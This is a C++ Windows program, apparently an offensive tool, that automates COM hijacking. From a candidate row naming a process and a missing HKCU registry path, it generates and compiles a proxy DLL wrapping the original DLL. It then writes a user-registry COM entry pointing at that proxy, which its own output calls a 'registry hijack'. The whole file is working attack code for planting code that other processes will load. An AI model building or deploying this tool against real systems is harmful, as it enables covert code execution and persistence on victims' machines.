#include <windows.h>

#include <algorithm>
#include <cctype>
#include <cstdio>
#include <cstdlib>
#include <filesystem>
#include <fstream>
#include <iostream>
#include <sstream>
#include <stdexcept>
#include <string>
#include <vector>

namespace fs = std::filesystem;

namespace {

std::string trim(std::string s) {
    auto notSpace = [](unsigned char ch) { return !std::isspace(ch); };
    s.erase(s.begin(), std::find_if(s.begin(), s.end(), notSpace));
    s.erase(std::find_if(s.rbegin(), s.rend(), notSpace).base(), s.end());
    return s;
}

std::wstring trimW(std::wstring s) {
    auto notSpace = [](wchar_t ch) { return !std::iswspace(ch); };
    s.erase(s.begin(), std::find_if(s.begin(), s.end(), notSpace));
    s.erase(std::find_if(s.rbegin(), s.rend(), notSpace).base(), s.end());
    return s;
}

std::string upperAscii(std::string s) {
    std::transform(s.begin(), s.end(), s.begin(),
                   [](unsigned char ch) { return static_cast<char>(std::toupper(ch)); });
    return s;
}

bool iequals(const std::string& a, const std::string& b) {
    return upperAscii(trim(a)) == upperAscii(trim(b));
}

std::wstring utf8ToWide(const std::string& text) {
    if (text.empty()) return {};
    const int size = MultiByteToWideChar(CP_UTF8, 0, text.c_str(), -1, nullptr, 0);
    if (size <= 0) throw std::runtime_error("Failed to convert UTF-8 to wide string.");
    std::wstring out(static_cast<std::size_t>(size), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, text.c_str(), -1, out.data(), size);
    if (!out.empty() && out.back() == L'\0') out.pop_back();
    return out;
}

std::string wideToUtf8(const std::wstring& text) {
    if (text.empty()) return {};
    const int size = WideCharToMultiByte(CP_UTF8, 0, text.c_str(), -1, nullptr, 0, nullptr, nullptr);
    if (size <= 0) throw std::runtime_error("Failed to convert wide string to UTF-8.");
    std::string out(static_cast<std::size_t>(size), '\0');
    WideCharToMultiByte(CP_UTF8, 0, text.c_str(), -1, out.data(), size, nullptr, nullptr);
    if (!out.empty() && out.back() == '\0') out.pop_back();
    return out;
}

std::wstring expandEnvironmentVariables(const std::wstring& input) {
    if (input.empty()) return input;
    DWORD required = ExpandEnvironmentStringsW(input.c_str(), nullptr, 0);
    if (required == 0) throw std::runtime_error("ExpandEnvironmentStringsW failed.");
    std::wstring out(required, L'\0');
    const DWORD written = ExpandEnvironmentStringsW(input.c_str(), out.data(), required);
    if (written == 0 || written > required) {
        throw std::runtime_error("ExpandEnvironmentStringsW failed while expanding path.");
    }
    if (!out.empty() && out.back() == L'\0') out.pop_back();
    return out;
}

bool readCsvRecord(std::istream& input, std::string& record) {
    record.clear();
    std::string line;
    bool inQuotes = false;
    bool gotAnything = false;

    while (std::getline(input, line)) {
        gotAnything = true;
        if (!record.empty()) record.push_back('\n');
        record += line;

        for (std::size_t i = 0; i < line.size(); ++i) {
            if (line[i] != '"') continue;
            if (inQuotes && i + 1 < line.size() && line[i + 1] == '"') {
                ++i;
            } else {
                inQuotes = !inQuotes;
            }
        }
        if (!inQuotes) return true;
    }
    return gotAnything;
}

std::vector<std::string> parseCsvRecord(const std::string& record) {
    std::vector<std::string> fields;
    std::string field;
    bool inQuotes = false;

    for (std::size_t i = 0; i < record.size(); ++i) {
        const char ch = record[i];
        if (inQuotes) {
            if (ch == '"') {
                if (i + 1 < record.size() && record[i + 1] == '"') {
                    field.push_back('"');
                    ++i;
                } else {
                    inQuotes = false;
                }
            } else {
                field.push_back(ch);
            }
        } else if (ch == '"') {
            inQuotes = true;
        } else if (ch == ',') {
            fields.push_back(field);
            field.clear();
        } else {
            field.push_back(ch);
        }
    }
    fields.push_back(field);
    return fields;
}

std::wstring normalizeRegistrySubkey(std::wstring path) {
    path = trimW(path);
    std::replace(path.begin(), path.end(), L'/', L'\\');

    static const wchar_t* prefixes[] = {
        L"HKCU\\", L"HKCU:", L"hkcu\\", L"hkcu:",
        L"HKEY_CURRENT_USER\\", L"HKEY_CURRENT_USER:"
    };
    for (const wchar_t* prefix : prefixes) {
        const std::size_t prefixLen = wcslen(prefix);
        if (path.size() >= prefixLen &&
            _wcsnicmp(path.c_str(), prefix, prefixLen) == 0) {
            path.erase(0, prefixLen);
            break;
        }
    }
    return path;
}

std::string getDllBaseName(const std::string& dllPath) {
    fs::path path = fs::path(utf8ToWide(dllPath)).filename();
    std::string name = wideToUtf8(path.wstring());
    if (name.size() >= 4 && iequals(name.substr(name.size() - 4), ".dll")) {
        name.resize(name.size() - 4);
    }
    if (name.empty()) {
        throw std::runtime_error("Could not determine DLL base name from path: " + dllPath);
    }
    return name;
}

struct CandidateInput {
    std::string process;
    std::string pid;
    std::string hkcuPath;
    std::string dllPath;
};

CandidateInput parseCandidateInput(const fs::path& inputPath) {
    std::ifstream input(inputPath, std::ios::binary);
    if (!input) throw std::runtime_error("Cannot open input file: " + inputPath.string());

    std::string record;
    if (!readCsvRecord(input, record)) {
        throw std::runtime_error("Input file is empty: " + inputPath.string());
    }

    const std::vector<std::string> fields = parseCsvRecord(record);
    if (fields.size() < 8) {
        throw std::runtime_error(
            "Input row must contain at least 8 CSV fields "
            "(Process, PID, Missing Time, HKCU Path, Fallback Time, Fallback Hive, "
            "Fallback Key Path, DLL Path).");
    }

    CandidateInput candidate;
    candidate.process = trim(fields[0]);
    candidate.pid = trim(fields[1]);
    candidate.hkcuPath = trim(fields[3]);
    candidate.dllPath = trim(fields[7]);

    if (candidate.hkcuPath.empty()) {
        throw std::runtime_error("HKCU Missing Path is empty in input row.");
    }
    if (candidate.dllPath.empty()) {
        throw std::runtime_error("DLL Path is empty in input row.");
    }
    return candidate;
}

std::wstring resolveDllPath(const std::string& rawDllPath) {
    const std::wstring expanded = expandEnvironmentVariables(utf8ToWide(rawDllPath));
    const fs::path resolved = fs::weakly_canonical(fs::absolute(expanded));
    if (!fs::exists(resolved)) {
        throw std::runtime_error("Original DLL not found: " + wideToUtf8(resolved.wstring()));
    }
    return resolved.wstring();
}

int runCommand(const std::wstring& command, const fs::path& workDir, std::string& combinedOutput) {
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;

    HANDLE readPipe = nullptr;
    HANDLE writePipe = nullptr;
    if (!CreatePipe(&readPipe, &writePipe, &sa, 0)) {
        throw std::runtime_error("CreatePipe failed.");
    }
    SetHandleInformation(readPipe, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = writePipe;
    si.hStdError = writePipe;

    PROCESS_INFORMATION pi{};
    std::wstring cmdLine = L"cmd.exe /c " + command;
    std::vector<wchar_t> mutableCmdLine(cmdLine.begin(), cmdLine.end());
    mutableCmdLine.push_back(L'\0');

    const BOOL created = CreateProcessW(
        nullptr,
        mutableCmdLine.data(),
        nullptr,
        nullptr,
        TRUE,
        CREATE_NO_WINDOW,
        nullptr,
        workDir.empty() ? nullptr : workDir.wstring().c_str(),
        &si,
        &pi);

    CloseHandle(writePipe);
    if (!created) {
        CloseHandle(readPipe);
        throw std::runtime_error("CreateProcess failed for command: " + wideToUtf8(command));
    }

    combinedOutput.clear();
    char buffer[4096];
    DWORD bytesRead = 0;
    while (ReadFile(readPipe, buffer, sizeof(buffer), &bytesRead, nullptr) && bytesRead > 0) {
        combinedOutput.append(buffer, buffer + bytesRead);
    }

    CloseHandle(readPipe);
    WaitForSingleObject(pi.hProcess, INFINITE);

    DWORD exitCode = 1;
    GetExitCodeProcess(pi.hProcess, &exitCode);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return static_cast<int>(exitCode);
}

void logCommandOutput(const std::string& label, const std::string& output) {
    if (output.empty()) return;
    std::cerr << label << ":\n" << output << '\n';
}

void ensureToolOnPath(const wchar_t* toolName) {
    wchar_t buffer[MAX_PATH];
    const DWORD found = SearchPathW(nullptr, toolName, nullptr, MAX_PATH, buffer, nullptr);
    if (found == 0 || found >= MAX_PATH) {
        std::ostringstream message;
        message << "Required tool not found on PATH: " << wideToUtf8(toolName)
                << ". Run this from the x64 Native Tools Command Prompt for VS.";
        throw std::runtime_error(message.str());
    }
}

void generateProxySources(
    const fs::path& projectRoot,
    const fs::path& buildDir,
    const std::wstring& originalDllPath,
    const std::string& dllBaseName,
    const std::string& pythonExe) {
    fs::create_directories(buildDir);

    const fs::path proxyScript = projectRoot / "generate_proxy.py";
    if (!fs::exists(proxyScript)) {
        throw std::runtime_error("Missing generate_proxy.py in project root.");
    }

    std::wostringstream command;
    command << utf8ToWide(pythonExe)
            << L" \"" << proxyScript.wstring() << L'"'
            << L" \"" << originalDllPath << L'"'
            << L' ' << utf8ToWide(dllBaseName);

    std::string output;
    const int exitCode = runCommand(command.str(), buildDir, output);
    logCommandOutput("[generate_proxy.py]", output);
    if (exitCode != 0) {
        throw std::runtime_error("generate_proxy.py failed with exit code " + std::to_string(exitCode));
    }

    const fs::path defFile = buildDir / (dllBaseName + ".def");
    const fs::path proxyCpp = buildDir / "proxy.cpp";
    const fs::path stubsAsm = buildDir / "stubs.asm";
    if (!fs::exists(defFile) || !fs::exists(proxyCpp) || !fs::exists(stubsAsm)) {
        throw std::runtime_error("Proxy generation did not produce expected source files.");
    }
}

fs::path buildProxyDll(const fs::path& buildDir, const std::string& dllBaseName) {
    ensureToolOnPath(L"ml64.exe");
    ensureToolOnPath(L"cl.exe");

    std::string output;
    int exitCode = runCommand(L"ml64.exe /nologo /c stubs.asm /Fo stubs.obj", buildDir, output);
    logCommandOutput("[ml64]", output);
    if (exitCode != 0) {
        throw std::runtime_error("ml64.exe failed with exit code " + std::to_string(exitCode));
    }

    std::wostringstream linkCommand;
    linkCommand << L"cl.exe /LD /nologo proxy.cpp stubs.obj"
                << L" /Fe:" << utf8ToWide(dllBaseName) << L".dll"
                << L" /link /DEF:" << utf8ToWide(dllBaseName) << L".def"
                << L" /SUBSYSTEM:WINDOWS user32.lib";

    output.clear();
    exitCode = runCommand(linkCommand.str(), buildDir, output);
    logCommandOutput("[cl]", output);
    if (exitCode != 0) {
        throw std::runtime_error("cl.exe failed with exit code " + std::to_string(exitCode));
    }

    const fs::path proxyDll = buildDir / (dllBaseName + ".dll");
    if (!fs::exists(proxyDll)) {
        throw std::runtime_error("Proxy DLL was not produced: " + proxyDll.string());
    }
    return fs::weakly_canonical(proxyDll);
}

void createHijackRegistry(const std::wstring& hkcuPath, const std::wstring& proxyDllPath) {
    const std::wstring subkey = normalizeRegistrySubkey(hkcuPath);
    if (subkey.empty()) {
        throw std::runtime_error("Registry subkey is empty after normalization.");
    }

    HKEY hKey = nullptr;
    LONG result = RegCreateKeyExW(
        HKEY_CURRENT_USER,
        subkey.c_str(),
        0,
        nullptr,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_CREATE_SUB_KEY,
        nullptr,
        &hKey,
        nullptr);

    if (result != ERROR_SUCCESS) {
        throw std::runtime_error("RegCreateKeyExW failed. Error: " + std::to_string(result));
    }

    result = RegSetValueExW(
        hKey,
        nullptr,
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(proxyDllPath.c_str()),
        static_cast<DWORD>((proxyDllPath.size() + 1) * sizeof(wchar_t)));

    if (result != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        throw std::runtime_error("Failed to set default DLL path. Error: " + std::to_string(result));
    }

    const wchar_t* threadingModel = L"Both";
    result = RegSetValueExW(
        hKey,
        L"ThreadingModel",
        0,
        REG_SZ,
        reinterpret_cast<const BYTE*>(threadingModel),
        static_cast<DWORD>((wcslen(threadingModel) + 1) * sizeof(wchar_t)));

    if (result != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        throw std::runtime_error("Failed to set ThreadingModel. Error: " + std::to_string(result));
    }

    RegCloseKey(hKey);

    std::wcout << L"[+] Registry entries created successfully.\n";
    std::wcout << L"    Subkey (relative) : " << subkey << L'\n';
    std::wcout << L"    Default value     : " << proxyDllPath << L'\n';
    std::wcout << L"    ThreadingModel    : Both\n";
}

struct PipelineOptions {
    fs::path inputPath = "input.txt";
    fs::path outputDir = "build";
    std::string pythonExe = "python";
    bool skipBuild = false;
    bool skipRegistry = false;
};

PipelineOptions parseArgs(int argc, char* argv[]) {
    PipelineOptions options;
    for (int i = 1; i < argc; ++i) {
        const std::string arg = argv[i];
        if (arg == "--input" && i + 1 < argc) {
            options.inputPath = argv[++i];
        } else if (arg == "--output-dir" && i + 1 < argc) {
            options.outputDir = argv[++i];
        } else if (arg == "--python" && i + 1 < argc) {
            options.pythonExe = argv[++i];
        } else if (arg == "--skip-build") {
            options.skipBuild = true;
        } else if (arg == "--skip-registry") {
            options.skipRegistry = true;
        } else if (arg == "--help" || arg == "-h") {
            std::cout
                << "Usage: " << argv[0] << " [options] [input.txt]\n"
                << "  --input <file>       Candidate row file (default: input.txt)\n"
                << "  --output-dir <dir>   Proxy build directory (default: build)\n"
                << "  --python <exe>       Python executable (default: python)\n"
                << "  --skip-build         Only run generate_proxy.py\n"
                << "  --skip-registry      Build proxy DLL but do not write HKCU key\n";
            std::exit(0);
        } else if (!arg.empty() && arg[0] == '-') {
            throw std::runtime_error("Unknown option: " + arg);
        } else if (options.inputPath == "input.txt") {
            options.inputPath = arg;
        } else {
            throw std::runtime_error("Unexpected argument: " + arg);
        }
    }
    return options;
}

} // namespace

int main(int argc, char* argv[]) {
    try {
        const PipelineOptions options = parseArgs(argc, argv);
        const fs::path projectRoot = fs::current_path();
        const fs::path inputPath = fs::absolute(options.inputPath);
        const fs::path buildDir = fs::absolute(options.outputDir);

        std::cout << "[*] Reading candidate row from: " << inputPath.string() << '\n';
        const CandidateInput candidate = parseCandidateInput(inputPath);

        const std::wstring originalDllPath = resolveDllPath(candidate.dllPath);
        const std::string dllBaseName = getDllBaseName(candidate.dllPath);

        std::wcout << L"[+] Process          : " << utf8ToWide(candidate.process) << L'\n';
        std::wcout << L"[+] PID              : " << utf8ToWide(candidate.pid) << L'\n';
        std::wcout << L"[+] HKCU path        : " << utf8ToWide(candidate.hkcuPath) << L'\n';
        std::wcout << L"[+] Original DLL     : " << originalDllPath << L'\n';
        std::wcout << L"[+] Proxy base name  : " << utf8ToWide(dllBaseName) << L'\n';

        std::cout << "[*] Generating proxy sources in: " << buildDir.string() << '\n';
        generateProxySources(projectRoot, buildDir, originalDllPath, dllBaseName, options.pythonExe);

        fs::path proxyDllPath;
        if (!options.skipBuild) {
            std::cout << "[*] Building proxy DLL...\n";
            proxyDllPath = buildProxyDll(buildDir, dllBaseName);
            std::wcout << L"[+] Proxy DLL built  : " << proxyDllPath.wstring() << L'\n';
        } else {
            proxyDllPath = fs::weakly_canonical(buildDir / (dllBaseName + ".dll"));
            std::cout << "[*] Skipping build step.\n";
        }

        if (!options.skipRegistry) {
            std::cout << "[*] Writing HKCU registry hijack...\n";
            createHijackRegistry(utf8ToWide(candidate.hkcuPath), proxyDllPath.wstring());
        } else {
            std::cout << "[*] Skipping registry step.\n";
        }

        std::cout << "[+] Pipeline completed successfully.\n";
        return 0;
    } catch (const std::exception& ex) {
        std::cerr << "[-] Error: " << ex.what() << '\n';
        return 1;
    }
}
